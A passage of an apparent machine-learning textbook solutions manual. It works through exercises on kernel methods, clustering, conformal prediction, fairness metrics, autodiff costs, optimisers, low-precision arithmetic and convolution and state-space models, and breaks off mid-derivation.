**(a) Workflow (i) — Cold-Start B2B Equipment Leasing ($n = 12{,}000, d = 140$, nightly GPU batch, no monotonicity):** Deploy **`TabPFN-v2` (or `TabICL`)** in-context prior-fitted Transformer inference. At $n = 12{,}000 \le 5 \times 10^4$ and $d = 140 \le 500$ with offline GPU availability, single-pass posterior predictive approximation avoids hyperparameter overfitting on scarce contracts and outperforms tuned GBDTs out-of-the-box; compute global and local attributions via validation-fold **Permutation Importance** or batched Shapley sampling.

**(b) Workflow (ii) — Inline Consumer Card Authorization ($n = 4.5 \times 10^7, d = 620$, $p_{99} \le 1.5\text{ ms}$ CPU SLA, monotonicity + adverse-action codes):** Deploy **`CatBoost`** (depth $D = 6$ oblivious trees) or depth-constrained **`LightGBM` / `XGBoost`** (`tree_method="hist"`, `max_depth = 6`) enforcing `monotone_constraints` on `debt_to_income` (`+1`). Encode high-cardinality `merchant_id` via out-of-time causal M-estimate target statistics ($m \ge 20$ computed strictly over matured prior labels) or CatBoost **Ordered Target Statistics**. At CPU serving time, a depth-$6$ oblivious tree evaluates $6$ branchless SIMD threshold comparisons to form a 6-bit integer index into a contiguous $2^6 = 64$-float ($256$-byte, L1-cache-resident) lookup table—avoiding the data-dependent pointer chasing and branch-predictor stalls of irregular leaf-wise trees—easily retiring $500$ trees in $< 0.25\text{ ms}$. Generate exact per-decline FCRA adverse-action reason codes via **`TreeSHAP`**:

$$
\hat{f}(\mathbf{x}_i) = \phi_0 + \sum_{j=1}^{620} \phi_{ij}
$$

ranking the top negative-margin contributors $\phi_{ij}$ deterministically per declined transaction.

---

## Chapter 6 Solutions — Kernel Methods, Probabilistic Clustering, and Manifold Geometry

### Solution 6.1

**(a) Hypersphere-to-hypercube volume ratios and shell concentration:** Evaluating $\frac{V_{\mathrm{sphere}}(d)}{V_{\mathrm{cube}}(d)} = \frac{\pi^{d/2}}{2^d \Gamma(d/2 + 1)}$:
- At $d = 4$ ($\Gamma(3) = 2! = 2$): $\frac{\pi^2}{16 \times 2} = \frac{\pi^2}{32} \approx \mathbf{0.3084}$ ($30.84\%$).
- At $d = 10$ ($\Gamma(6) = 5! = 120$): $\frac{\pi^5}{1024 \times 120} = \frac{306.0197}{122880} \approx \mathbf{2.4904 \times 10^{-3}}$ ($0.249\%$).
- At $d = 50, \epsilon = 0.05$: outer shell fraction equals $1 - (1 - 0.05)^{50} = 1 - 0.95^{50} \approx 1 - 0.076945 = \mathbf{0.9231}$ ($92.31\%$ of the ball's volume concentrates in the outermost $5\%$ of radius).

**(b) Exact dual RBF-SVM versus Random Fourier Feature (`RFF`) query complexity:** Exact dual scoring over $n_{\mathrm{SV}} = 50{,}000$ support vectors in $d = 64$ evaluates:

$$
f(\mathbf{x}) = \sum_{i \in \mathcal{S}} \alpha_i y_i \exp\!\big(-\gamma\|\mathbf{x}_i - \mathbf{x}\|_2^2\big) + b
$$

requiring $50{,}000 \times 64 = 3{,}200{,}000$ coordinate difference-and-square operations plus $50{,}000$ weighted-sum MACs ($\mathbf{3.25 \times 10^6}$ MACs and $50{,}000$ transcendental `exp` calls per query). An `RFF` primal linear model with $D = 1{,}024$ draws $\mathbf{W}_{ij} \stackrel{\mathrm{i.i.d.}}{\sim} \mathcal{N}(0, 2\gamma) = \mathcal{N}(0, 1.0)$ and uniform random phase $\mathbf{b} \sim \mathcal{U}(0, 2\pi)^{1024}$, executing $\mathbf{W}\mathbf{x}$ ($1{,}024 \times 64 = 65{,}536$ MACs), $1{,}024$ `cos` calls, and $\mathbf{w}^\top \mathbf{z}(\mathbf{x})$ ($1{,}024$ MACs) $= \mathbf{66{,}560}$ MACs—a **$48.8\times$ per-query compute reduction** independent of $n$.

### Solution 6.2

**(a) Isolation Forest normalizing depth and anomaly scores:** With $\psi = 256$ and $H_{255} = 6.1243$, the average unsuccessful BST depth is:

$$
c(256) = 2 H_{255} - \frac{2(255)}{256} = 12.2486 - 1.9921875 = \mathbf{10.2564}
$$

Evaluating $s(\mathbf{x}, 256) = 2^{-\mathbb{E}[h(\mathbf{x})] / c(256)}$ gives $s(\mathbf{x}_{\mathrm{anom}}, 256) = 2^{-2.1 / 10.2564} = 2^{-0.20475} \approx \mathbf{0.8677}$ (clear isolated anomaly near $1.0$) versus $s(\mathbf{x}_{\mathrm{norm}}, 256) = 2^{-10.2 / 10.2564} = 2^{-0.99450} \approx \mathbf{0.5019}$ (indistinguishable normal interior density).

**(b) Exact 1D GMM E-step responsibility and singular covariance divergence:** At $x = 3.0$, weighted component densities equal $\pi_1 \mathcal{N}(3 \mid 0, 1) = \frac{0.8}{\sqrt{2\pi}}e^{-9/2} = \frac{0.8 e^{-4.5}}{\sqrt{2\pi}}$ and $\pi_2 \mathcal{N}(3 \mid 3, 4) = \frac{0.2}{\sqrt{2\pi \cdot 4}}e^0 = \frac{0.1}{\sqrt{2\pi}}$. Canceling $(2\pi)^{-1/2}$ yields:

$$
\gamma_2(3.0) = \frac{0.1}{0.1 + 0.8 e^{-4.5}} = \frac{1}{1 + 8 e^{-4.5}} \approx \frac{1}{1 + 0.08887} \approx \mathbf{0.9184}
$$

If an unregularized component $c$ centers exactly on one training sample $\boldsymbol{\mu}_c = \mathbf{x}_{i^*}$ while $\sigma_c^2 \to 0^+$, its density contribution $\pi_c (2\pi\sigma_c^2)^{-d/2}\exp(0) \to +\infty$ while remaining samples stay supported by the other components ($c' \ne c$), driving total marginal log-likelihood $\sum_{i=1}^n \ln p(\mathbf{x}_i \mid \boldsymbol{\Theta}) \to +\infty$. Adding $\epsilon_{\mathrm{reg}}\mathbf{I}_d$ ($\epsilon_{\mathrm{reg}} \ge 10^{-6}$) bounds $\det(\boldsymbol{\Sigma}_c) \ge \epsilon_{\mathrm{reg}}^d > 0$ and prevents singular collapse.

### Solution 6.3

**(a) Augmented $(k + 1) \times (k + 1)$ ALS normal equations:** Let $\Omega_u = \{i : (u, i) \in \Omega\}$ index the $n_u = |\Omega_u|$ items rated by user $u$, define residual target vector $\mathbf{y}_u \in \mathbb{R}^{n_u}$ with entries $y_{u,i} = r_{ui} - \mu - b_i$, augmented design matrix $\widetilde{\mathbf{V}}_u = [\mathbf{1}_{n_u},\; \mathbf{V}_{\Omega_u}] \in \mathbb{R}^{n_u \times (k+1)}$, and $\tilde{\mathbf{u}}_u = [b_u, \mathbf{u}_u^\top]^\top \in \mathbb{R}^{k+1}$. Isolating all terms in the Biased Matrix Factorization objective involving user $u$ gives:

$$
\mathcal{J}(\tilde{\mathbf{u}}_u) = \|\mathbf{y}_u - \widetilde{\mathbf{V}}_u \tilde{\mathbf{u}}_u\|_2^2 + \lambda \|\tilde{\mathbf{u}}_u\|_2^2
$$

Setting $\nabla_{\tilde{\mathbf{u}}_u}\mathcal{J} = -2\widetilde{\mathbf{V}}_u^\top(\mathbf{y}_u - \widetilde{\mathbf{V}}_u\tilde{\mathbf{u}}_u) + 2\lambda\tilde{\mathbf{u}}_u = \mathbf{0}$ yields the exact SPD Ridge system $(\widetilde{\mathbf{V}}_u^\top \widetilde{\mathbf{V}}_u + \lambda \mathbf{I}_{k+1})\tilde{\mathbf{u}}_u = \widetilde{\mathbf{V}}_u^\top \mathbf{y}_u$, matching `np.linalg.solve(V_aug.T @ V_aug + eye_kp1, V_aug.T @ rhs)` in `Listing 6.1`.

**(b) Cold-start item collapse and hybrid architecture:** For a brand-new item $i_{\mathrm{new}}$ with $\Omega_{i_{\mathrm{new}}} = \emptyset$, the item regularizer $\lambda(b_{i_{\mathrm{new}}}^2 + \|\mathbf{v}_{i_{\mathrm{new}}}\|_2^2)$ forces optimal $b_{i_{\mathrm{new}}}^* = 0$ and $\mathbf{v}_{i_{\mathrm{new}}}^* = \mathbf{0}$, collapsing predicted ratings to $\hat{r}_{u, i_{\mathrm{new}}} = \mu + b_u$ (completely unpersonalized across item attributes). Production systems remedy cold-start collapse by pairing collaborative ID embeddings with a **Two-Tower / Factorization-Machine content encoder** $g_{\boldsymbol{\phi}}(\mathbf{x}_{i_{\mathrm{new}}}^{\mathrm{meta}})$ trained to predict warm item embeddings $\mathbf{v}_i$ from catalog text, image, and category attributes, combined with $\varepsilon$-greedy or Thompson-sampling exploration to gather initial interaction pairs rapidly.

---

## Chapter 7 Solutions — Calibration, Conformal Uncertainty, Time Series, and Algorithmic Fairness

### Solution 7.1

**(a) Bayes cost-optimal threshold:** With $C_{\mathrm{FP}} = \$150$ and $C_{\mathrm{FN}} = \$2{,}850$, expected conditional clinical cost is minimized by alerting whenever $\hat{p}_{\mathrm{real}}(\mathbf{x})$ exceeds:

$$
\tau^* = \frac{C_{\mathrm{FP}}}{C_{\mathrm{FP}} + C_{\mathrm{FN}}} = \frac{150}{150 + 2850} = \frac{150}{3000} = \mathbf{0.05} \;\; (5.0\%)
$$

**(b) Exact log-odds prior-shift correction and decision reversal:** Given $\hat{p}_{\mathrm{train}}(\mathbf{x}) = 0.50$ ($\mathrm{logit}(0.50) = 0.0$), $\pi_{\mathrm{train}} = 0.20$, and $\pi_{\mathrm{real}} = 0.01$:

$$
\mathrm{logit}\big(\hat{p}_{\mathrm{real}}(\mathbf{x})\big) = 0.0 + \ln\frac{0.01}{0.99} - \ln\frac{0.20}{0.80} = \ln\!\left(\frac{1}{99} \cdot \frac{4}{1}\right) = \ln\!\left(\frac{4}{99}\right) \approx -3.2088
$$

Inverting the logit yields $\hat{p}_{\mathrm{real}}(\mathbf{x}) = \frac{4 / 99}{1 + 4 / 99} = \frac{4}{103} \approx \mathbf{0.03883}$ ($3.88\%$). Expected cost of alerting equals $(1 - \frac{4}{103})(\$150) = \frac{99}{103}(\$150) \approx \mathbf{\$144.17}$, whereas expected cost of withholding equals $\frac{4}{103}(\$2{,}850) \approx \mathbf{\$110.68}$. Withholding the alert is Bayes-optimal ($\hat{p}_{\mathrm{real}} = 3.88\% < \tau^* = 5.0\%$), saving $\$33.50$ per similar encounter; serving the uncorrected downsampled score $\hat{p}_{\mathrm{train}} = 0.50 \ge 0.05$ falsely overstates sepsis risk by $12.9\times$ and triggers an erroneous clinical alarm.

### Solution 7.2

**(a) Finite-sample conformal order statistic and coverage bounds:** For $n_{\mathrm{cal}} = 19$ and $1 - \alpha = 0.90$ ($\alpha = 0.10 \ge 1/20$), $k = \lceil (19 + 1)(0.90) \rceil = \lceil 18.0 \rceil = \mathbf{18}$ ($18\text{th}$ smallest calibration score). When $(s_1, \dots, s_{19}, s_{20})$ are exchangeable and almost surely continuous (no ties), the rank $R_{20} \in \{1, \dots, 20\}$ of test score $s_{20}$ among all $20$ values is discrete uniform ($\mathbb{P}(R_{20} = r) = \frac{1}{20}$). Because $s_{20} \le s_{(k)}$ among $\{s_1, \dots, s_{19}\}$ holds if and only if $R_{20} \le k$, exact marginal coverage equals $\mathbb{P}(R_{20} \le k) = \frac{\lceil (n + 1)(1 - \alpha) \rceil}{n + 1}$. Using $x \le \lceil x \rceil < x + 1$ directly establishes $1 - \alpha \le \frac{\lceil (n + 1)(1 - \alpha) \rceil}{n + 1} < 1 - \alpha + \frac{1}{n + 1} = 0.95$ (equaling exactly $\frac{18}{20} = 0.90$ at $n_{\mathrm{cal}} = 19$).

**(b) Split Conformal versus CQR interval comparison:**
- **Split Conformal ($\hat{q}_{\mathrm{split}} = 6.2$):** Emits constant-width intervals $[50.0 - 6.2,\; 50.0 + 6.2] = \mathbf{[43.8,\; 56.2]}$ (width $\mathbf{12.4}$) at *both* $\mathbf{x}_L$ and $\mathbf{x}_H$—wastefully wide on stable inputs and severely under-covering volatile inputs locally.
- **CQR ($\hat{q}_{\mathrm{cqr}} = -0.3$):** Tightens slightly conservative base quantiles cleanly while preserving heteroscedastic adaptation: at $\mathbf{x}_L$, $[48.2 - (-0.3),\; 51.8 + (-0.3)] = \mathbf{[48.5,\; 51.5]}$ (width $\mathbf{3.0}$, $4.13\times$ sharper); at $\mathbf{x}_H$, $[39.0 - (-0.3),\; 61.0 + (-0.3)] = \mathbf{[39.3,\; 60.7]}$ (width $\mathbf{21.4}$, expanding automatically to maintain local validity).

### Solution 7.3

**(a) Chouldechova-Kleinberg FPR disparity computation:** Substituting $\mathrm{PPV}_g = 0.60$ ($\frac{1 - \mathrm{PPV}_g}{\mathrm{PPV}_g} = \frac{2}{3}$) and $\mathrm{TPR}_g = 0.72$ into $\mathrm{FPR}_g = \frac{p_g}{1 - p_g}\frac{1 - \mathrm{PPV}_g}{\mathrm{PPV}_g}\mathrm{TPR}_g$:

$$
\mathrm{FPR}_a = \frac{0.10}{0.90}\cdot\frac{2}{3}\cdot 0.72 = \frac{1}{9}(0.48) = \frac{4}{75} \approx \mathbf{0.0533}, \qquad \mathrm{FPR}_b = \frac{0.25}{0.75}\cdot\frac{2}{3}\cdot 0.72 = \frac{1}{3}(0.48) = \mathbf{0.1600}
$$

The False Positive Rate gap equals $\mathrm{FPR}_b - \mathrm{FPR}_a = 0.1600 - 0.0533 = \frac{8}{75} \approx \mathbf{0.1067}$ ($3\times$ higher false-rejection rate in group $b$). Because $\frac{p_a}{1 - p_a} \ne \frac{p_b}{1 - p_b}$ while $\mathrm{PPV} \in (0, 1)$ and $\mathrm{TPR} > 0$, enforcing $\mathrm{PPV}_a = \mathrm{PPV}_b$ and $\mathrm{TPR}_a = \mathrm{TPR}_b$ algebraically prohibits $\mathrm{FPR}_a = \mathrm{FPR}_b$ (violating Equalized Odds).

**(b) Purged and embargoed Combinatorial CV admissibility inequalities:** With label horizon $h = 30$ days ($t_{i,\mathrm{end}} = t_i + 30$), validation event window $[t_{\mathrm{val,min}}, t_{\mathrm{val,end}}]$ (maturing at $t_{\mathrm{val,max}} = t_{\mathrm{val,end}} + 30$), and $7$-day feature autocorrelation ($\Delta_{\mathrm{purge}} = 7$, $\delta_{\mathrm{embargo}} = 7$):
1. **Pre-validation training purge:** Retain pre-validation rows strictly satisfying $t_i + 30 \le t_{\mathrm{val,min}} - \Delta_{\mathrm{purge}}$ (i.e., $t_i \le t_{\mathrm{val,min}} - 30$, or $t_i \le t_{\mathrm{val,min}} - 37$ with an extra $7$-day feature buffer).
2. **Post-validation training embargo:** Retain post-validation rows strictly satisfying $t_i > t_{\mathrm{val,max}} + \delta_{\mathrm{embargo}} = t_{\mathrm{val,end}} + 37$, preventing validation outcomes and autocorrelated velocity features from leaking into post-fold training bags.

---

## Chapter 8 Solutions — Automatic Differentiation, Adaptive Preconditioners, and Maximal Update Scaling

### Solution 8.1

**(a) Parameter count and Forward JVP versus Reverse VJP FLOPs:** With $L = 32, B = 2{,}048, d = 4{,}096$:
- Total parameters: $P = L d^2 = 32 \times 4{,}096^2 = 2^{29} = \mathbf{536{,}870{,}912}$ ($\approx 536.87\text{M}$).
- Forward-pass FLOPs: $32 \times (2 B d^2) = 2 B P = 2 \times 2{,}048 \times 2^{29} = 2^{41} \approx \mathbf{2.1990 \times 10^{12}\text{ FLOPs}}$ ($2.20\text{ TFLOPs}$).
- Reverse-mode VJP backward FLOPs: each layer executes two VJP GEMMs ($\nabla_{\mathbf{X}_l}\mathcal{L} = (\nabla_{\mathbf{Y}_l}\mathcal{L})\mathbf{W}_l^\top$ and $\nabla_{\mathbf{W}_l}\mathcal{L} = \mathbf{X}_l^\top \nabla_{\mathbf{Y}_l}\mathcal{L}$), totaling $4 B P = 2^{42} \approx \mathbf{4.3980 \times 10^{12}\text{ FLOPs}}$ ($4.40\text{ TFLOPs}$, giving $6.60\text{ TFLOPs}$ total forward + backward in $O(1)$ sweep).
- Forward-mode JVP cost: assembling $\nabla_{\boldsymbol{\theta}}\mathcal{L} \in \mathbb{R}^P$ requires seeding all $P$ basis vectors, demanding **$P = 536{,}870{,}912$ forward-equivalent tangent sweeps** ($\approx 1.18 \times 10^{21}$ tangent FLOPs).

**(b) HBM activation cache with and without $\sqrt{L}$ checkpointing:** Each `BF16` activation tensor $\mathbf{X}_l \in \mathbb{R}^{2048 \times 4096}$ occupies $2{,}048 \times 4{,}096 \times 2 = 16{,}777{,}216\text{ bytes} = 16\text{ MiB}$. Caching all $32$ layers consumes $32 \times 16\text{ MiB} = \mathbf{512\text{ MiB}}$. Storing only $8$ segment boundaries ($128\text{ MiB}$) plus $3$ transient intra-segment activations during one $4$-layer segment's backward recomputation ($48\text{ MiB}$) reduces peak cached HBM to **$176\text{ MiB}$** ($2.91\times$ savings) while adding one forward recomputation pass ($8 B P \approx \mathbf{8.80\text{ TFLOPs}}$ total, $+33.3\%$ compute).

### Solution 8.2

**(a) LeakyReLU Kaiming initialization proof and 24-layer Xavier collapse:** For $x = \max(\alpha z, z)$ over symmetric zero-mean $p(z) = p(-z)$:

$$
\mathbb{E}[x^2] = \int_{-\infty}^0 \alpha^2 z^2 p(z)\,dz + \int_0^\infty z^2 p(z)\,dz = \left(\frac{\alpha^2}{2} + \frac{1}{2}\right)\mathrm{Var}(z) = \frac{1 + \alpha^2}{2}\mathrm{Var}(z)
$$

Substituting into $\mathrm{Var}(z^{(l)}) = n_{\mathrm{in}}\mathrm{Var}(W)\mathbb{E}[(x^{(l)})^2]$ and enforcing $\mathrm{Var}(z^{(l)}) = \mathrm{Var}(z^{(l-1)})$ yields $\mathrm{Var}(W) = \mathbf{\frac{2}{(1 + \alpha^2)n_{\mathrm{in}}}}$. Pairing fan-in Xavier $\mathrm{Var}(W) = 1 / n_{\mathrm{in}}$ with standard `ReLU` ($\alpha = 0$) halves signal variance at every layer, attenuating 24-layer variance by $2^{-24} = \frac{1}{16{,}777{,}216} \approx \mathbf{5.96 \times 10^{-8}}$.

**(b) Coupled `Adam + L2` versus `AdamW` per-coordinate shrinkage:** With $\eta = 10^{-3}, \lambda = 0.10, \epsilon = 10^{-8}$, decoupled **`AdamW`** shrinks both coordinates identically by $\eta\lambda = \mathbf{1.0 \times 10^{-4}}$ ($0.01\%$ contraction). Coupled **`Adam + L2`** shrinks coordinate $i$ by $\frac{\eta\lambda}{\sqrt{\hat{v}_{t,i}} + \epsilon}$, yielding $\frac{10^{-4}}{2.0 + 10^{-8}} \approx \mathbf{5.0 \times 10^{-5}}$ on the active weight ($2\times$ under-regularized) versus $\frac{10^{-4}}{10^{-4} + 10^{-8}} \approx \mathbf{0.9999}$ ($99.99\%$ single-step wipeout—$20{,}000\times$ distortion!) on the dormant weight.

### Solution 8.3

**(a) Muon singular-value polynomial and Frobenius normalization:** Writing the SVD $\mathbf{X}_k = \mathbf{U}\boldsymbol{\Sigma}_k \mathbf{V}^\top$, $\mathbf{A}_k = \mathbf{X}_k\mathbf{X}_k^\top = \mathbf{U}\boldsymbol{\Sigma}_k^2\mathbf{U}^\top$ maps each singular value independently via $\sigma_{k+1} = \phi(\sigma_k) = 3.4445\sigma_k - 4.7750\sigma_k^3 + 2.0315\sigma_k^5$. At $\sigma = 0.5$, $\phi(0.5) = 1.72225 - 0.596875 + 0.063484 = \mathbf{1.1889}$ (amplified toward unity); at $\sigma = 2.0$, $\phi(2.0) = 6.889 - 38.200 + 65.008 = \mathbf{33.697}$ (diverging explosively to $+\infty$ above the unstable fixed point $\sigma \approx 1.264$). Because $\|\mathbf{M}_t\|_F = \sqrt{\sum_i \sigma_i(\mathbf{M}_t)^2} \ge \sigma_{\max}(\mathbf{M}_t)$, opening with $\mathbf{X}_0 = \mathbf{M}_t / (\|\mathbf{M}_t\|_F + \epsilon)$ guarantees $\sigma_{\max}(\mathbf{X}_0) < 1$, locking all singular values inside the stable basin $(0, 1]$.

**(b) Rectangular left- versus right-Gram FLOP savings ($m = 4{,}096, n = 11{,}008$):** One left-Gram step ($\mathbf{A}_k \in \mathbb{R}^{m \times m}$, $\mathbf{A}_k^2$, and $(b\mathbf{A}_k + c\mathbf{A}_k^2)\mathbf{X}_k$) costs $4 m^2 n + 2 m^3$ FLOPs ($8.7617 \times 10^{11}$ FLOPs/iter $\implies \mathbf{4.3809 \times 10^{12}\text{ FLOPs}}$ over $5$ steps). Forming the right Gram ($\mathbf{X}_k^\top \mathbf{X}_k \in \mathbb{R}^{n \times n}$) costs $4 m n^2 + 2 n^3$ FLOPs ($4.6532 \times 10^{12}$ FLOPs/iter $\implies \mathbf{2.3266 \times 10^{13}\text{ FLOPs}}$ over $5$ steps). Selecting the smaller $4{,}096 \times 4{,}096$ Gram saves **$1.8885 \times 10^{13}$ FLOPs ($18.88\text{ TFLOPs}$, a $5.31\times$ reduction)** per matrix update.

**(c) Zero-shot $\mu\text{P}$ learning-rate transfer ($1{,}024 \to 4{,}096$):** At width multiplier $m_d = 4{,}096 / 1{,}024 = 4$, embedding learning rate stays invariant at $\eta_{\mathrm{emb}} = \mathbf{8.0 \times 10^{-4}}$, while 2D hidden learning rate scales as $\eta_{\mathrm{hidden}} = (8.0 \times 10^{-4}) / 4 = \mathbf{2.0 \times 10^{-4}}$.

---

## Chapter 9 Solutions — Residual Highways, Normalization, Low-Precision Arithmetic, and Kernel Fusion

### Solution 9.1

**(a) Unbranched 48-layer Jacobian attenuation:** By spectral submultiplicativity across $L = 48$ layers with $\|\mathbf{J}_k\|_2 \le 0.85$:

$$
\frac{\|\nabla_{\mathbf{x}_0}\mathcal{L}\|_2}{\|\nabla_{\mathbf{x}_{48}}\mathcal{L}\|_2} \le \prod_{k=0}^{47} \|\mathbf{J}_k^\top\|_2 \le 0.85^{48} \approx \mathbf{4.0936 \times 10^{-4}}
$$

attenuating Layer-0 gradients by at least $2{,}443\times$.

**(b) Pre-Norm trunk variance accumulation and $1 / \sqrt{2L}$ output projection scaling:** Summing $2L = 96$ independent zero-mean residual branches of unit variance onto $\mathrm{Var}(x_{0,i}) = 1.0$ inflates terminal trunk variance to $\mathrm{Var}(x_{96,i}) = 1.0 + 96(1.0) = \mathbf{97.0}$. Scaling each sub-block's final linear matrix ($\mathbf{W}_O, \mathbf{W}_d$) by $\alpha_{\mathrm{res}}$ multiplies each branch's output variance by $\alpha_{\mathrm{res}}^2$; enforcing $\sum_{k=1}^{96} \alpha_{\mathrm{res}}^2 (1.0) = 1.0$ yields $\alpha_{\mathrm{res}} = \frac{1}{\sqrt{2L}} = \frac{1}{\sqrt{96}} = \frac{1}{4\sqrt{6}} \approx \mathbf{0.1021}$, stabilizing terminal trunk variance at $\mathrm{Var}(x_{96,i}) = 2.0$ for arbitrary depth.

### Solution 9.2

**(a) Exact `RoPE`-invariant `QK-Norm` proof and numerical ceiling ($d_k = 128$):** Writing $\mathrm{RMSNorm}(\mathbf{q}) = \frac{\sqrt{d_k}\,\mathbf{q}}{\sqrt{\|\mathbf{q}\|_2^2 + d_k\epsilon}} \odot \mathbf{g}_q = \sqrt{d_k}(\hat{\mathbf{q}} \odot \mathbf{g}_q)$, strict positivity $\epsilon = 10^{-6} > 0$ guarantees $\|\hat{\mathbf{q}}\|_2 = \frac{\|\mathbf{q}\|_2}{\sqrt{\|\mathbf{q}\|_2^2 + 128\epsilon}} < 1$ even at $\|\mathbf{q}\|_2 = 10^4$, so $\|\mathrm{RMSNorm}(\mathbf{q})\|_2 \le \sqrt{d_k}\|\hat{\mathbf{q}}\|_2\|\mathbf{g}_q\|_\infty < \sqrt{128}\|\mathbf{g}_q\|_\infty$. Because orthogonal rotations $\mathbf{R}_m, \mathbf{R}_n \in O(128)$ satisfy $\|\mathbf{R}_m\mathbf{u}\|_2 = \|\mathbf{u}\|_2$, Cauchy-Schwarz bounds the scaled dot product by:

$$
\frac{\big|(\mathbf{R}_m\mathrm{RMSNorm}(\mathbf{q}))^\top (\mathbf{R}_n\mathrm{RMSNorm}(\mathbf{k}))\big|}{\sqrt{128}} < \frac{\sqrt{128}\|\mathbf{g}_q\|_\infty \cdot \sqrt{128}\|\mathbf{g}_k\|_\infty}{\sqrt{128}} = \sqrt{128}\,(1.2)(1.5) = 14.4\sqrt{2} \approx \mathbf{20.3647}
$$

**(b) `BF16` softmax underflow without `QK-Norm`:** At $z_1 = 95.0, z_2 = 0.0$, $p_2 = (e^{95} + 1)^{-1} \approx \mathbf{5.521 \times 10^{-42}}$, which falls strictly below `BF16`'s smallest representable subnormal $2^{-133} \approx 9.184 \times 10^{-41}$—flushing `BF16(p_2)` to exact `0.0` and annihilating softmax gradient flow across key $2$. Under unit-gain `QK-Norm`, every logit lies inside $[-\sqrt{128}, +\sqrt{128}] \approx [-11.3137, +11.3137]$, bounding $z_1 - z_2 \le 22.6274$ so $p_2 \ge (e^{22.6274} + 1)^{-1} \approx \mathbf{1.489 \times 10^{-10}}$—nearly twenty-nine orders of magnitude safely inside normal `BF16` range ($1.18 \times 10^{-38}$).

### Solution 9.3

**(a) IEEE-754 mantissa spacings and `BF16` stagnation threshold:** On $[1.0, 2.0)$ (exponent $2^0$), $\mathrm{ulp}(1.5) = 2^{-M}$ equals:
- **`FP32` (`M = 23`):** $2^{-23} \approx \mathbf{1.1921 \times 10^{-7}}$
- **`FP16` (`M = 10`):** $2^{-10} = \mathbf{9.7656 \times 10^{-4}}$
- **`BF16` (`M = 7`):** $2^{-7} = \mathbf{7.8125 \times 10^{-3}}$
- **`FP8 E4M3` (`M = 3`):** $2^{-3} = \mathbf{0.1250}$

Because `1.5` (`1.1000000_2` in `BF16`) sits strictly interior to $[1.0, 2.0)$ with an even trailing mantissa bit (`0`), IEEE round-to-nearest-even rounds $1.5 - \eta$ back to `1.5` for all learning rates $\eta \le \eta_{\min} = \frac{1}{2}\mathrm{ulp}_{\mathrm{BF16}}(1.5) = 2^{-8} = \mathbf{3.90625 \times 10^{-3}}$—stalling every standard LLM learning rate ($\eta \in [10^{-5}, 10^{-3}]$) unless `FP32` master weights accumulate updates.

**(b) HBM-bound `RMSNorm` latency before and after Triton SRAM fusion:** With $\mathrm{sizeof}(\mathbf{X}) = 4{,}096^2 \times 2 = 33{,}554{,}432\text{ bytes}$ ($32\text{ MiB}$) and effective bandwidth $B_{\mathrm{HBM}} = 3.35 \times 10^{12}\text{ bytes/s}$:

$$
t_{\mathrm{eager}} = \frac{5 \times 33{,}554{,}432}{3.35 \times 10^{12}} \approx \mathbf{50.08\;\mu\text{s}}, \qquad t_{\mathrm{fused}} = \frac{2 \times 33{,}554{,}432}{3.35 \times 10^{12}} \approx \mathbf{20.03\;\mu\text{s}}
$$

yielding a **$2.50\times$ wall-clock kernel speedup** purely from eliminating intermediate HBM tensor materializations.

---

## Chapter 10 Solutions — Inductive Biases: Convolutions, State-Space Duality, Contrastive SSL, and Latent Variables

### Solution 10.1

**(a) Padding schedule and exponential receptive-field growth:** To preserve spatial resolution $H_{\mathrm{out}} = H_{\mathrm{in}} = 128$ under unit stride $S_l = 1$ and kernel width $K = 3$, substitute into the lattice floor formula:

$$
H_{\mathrm{out}} = 128 + 2P_l - D_l(3 - 1) = 128 \quad \Longrightarrow \quad P_l = D_l
$$

Across $D_l = 2^{l-1}$ for $l \in \{1, 2, 3, 4\}$, the exact symmetric zero-paddings are $(P_1, P_2, P_3, P_4) = (1, 2, 4, 8)$. Because every layer uses unit stride ($J_{l-1} = \prod_{i=1}^{l-1} S_i = 1$), the receptive-field recurrence $R_l = R_{l-1} + D_l(K - 1)J_{l-1}$ from $R_0 = 1$ yields $R_1 = 3$, $R_2 = 7$, $R_3 = 15$, and:

$$
R_4 = 1 + (3 - 1)\sum_{l=1}^{4} 2^{l-1} = 1 + 2(1 + 2 + 4 + 8) = 31\text{ input pixels}
$$

**(b) Standard versus depthwise-separable arithmetic work:** At $H_{\mathrm{out}} W_{\mathrm{out}} = 128 \times 128 = 16{,}384$ spatial sites and $C_{\mathrm{in}} = C_{\mathrm{out}} = 256$:
- **Standard $3 \times 3$ stack ($4$ layers):** Each layer performs $16{,}384 \times 9 \times 256 \times 256 = 9{,}663{,}676{,}416$ MACs, totaling **$38{,}654{,}705{,}664\text{ MACs}$** ($\approx 38.65\text{ GMACs}$).
- **Depthwise-separable stack ($4$ layers):** Each layer performs $16{,}384 \times 256 \times (9 + 256) = 1{,}111{,}490{,}560$ MACs, totaling **$4{,}445{,}962{,}240\text{ MACs}$** ($\approx 4.45\text{ GMACs}$).

Taking the exact ratio confirms the theoretical closed form:

$$
\frac{\mathrm{MACs}_{\mathrm{Standard}}}{\mathrm{MACs}_{\mathrm{DW\text{-}Sep}}} = \left(\frac{1}{256} + \frac{1}{9}\right)^{-1} = \frac{2{,}304}{265} \approx 8.6943\times\text{ speedup}
$$

### Solution 10.2

**(a) Algebraic unrolling to causal masked linear attention:** Starting from $\mathbf{h}_0 = \mathbf{0}$ and $\mathbf{h}_t = a_t \mathbf{h}_{t-1} + \mathbf{b}_t x_t$, induction over $t \ge 1$ expands the state as a weighted sum over all past inputs $s \le t$:

$$
\mathbf{h}_t = \sum_{s=1}^{t} \left(\prod_{k=s+1}^{t} a_k\right)\mathbf{b}_s x_s = \sum_{s=1}^{L} L_{t, s}\,\mathbf{b}_s x_s
$$

where the empty product at $s = t$ equals $L_{t,t} = 1$ and $L_{t,s} = 0$ for $s > t$. Projecting onto readout $\mathbf{c}_t$ gives $y_t = \mathbf{c}_t^\top \mathbf{h}_t = \sum_{s=1}^{L} L_{t,s}(\mathbf{c}_t^\top \mathbf{b}_s)x_s = \sum_{s=1}^{L} \left(\mathbf{L} \odot (\mathbf{C}\mathbf{B}^\top)\right)_{t,s} x_s$, proving $\mathbf{y} = (\mathbf{L} \odot (\mathbf{C}\mathbf{B}^\top))\mathbf{x}$ identically.

**(b) Off-diagonal rank-$1$ factorization ($1$-semiseparability):** Fix any split index $1 \le m < L$. For any future row $t \in \{m+1, \dots, L\}$ and past column $s \in \{1, \dots, m\}$, split the decay product at boundary $m$:

$$
